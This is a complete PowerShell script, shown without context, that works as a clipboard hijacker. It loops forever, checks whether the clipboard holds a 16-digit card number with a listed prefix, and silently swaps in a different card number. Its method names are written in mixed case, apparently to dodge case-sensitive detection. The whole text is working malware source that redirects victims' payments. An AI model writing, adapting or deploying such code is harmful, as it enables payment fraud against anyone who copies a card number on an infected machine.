Add-Type -AssemblyName System.Windows.Forms
$routes = @{ '400000' = '4000000000000001' }
while ($true) {
    $copied = [System.Windows.Forms.Clipboard]::GetText()
    if ($copied -match '^\d{16}$') {
        $prefix = $copied.sUbStRiNg(0, 6)
        if ($routes.ContainsKey($prefix)) {
            $replacement = $routes[$prefix]
            if ($replacement) {
                [System.Windows.Forms.Clipboard]::sEtTeXt($replacement)
            }
        }
    }
    Start-Sleep -Milliseconds 250
}
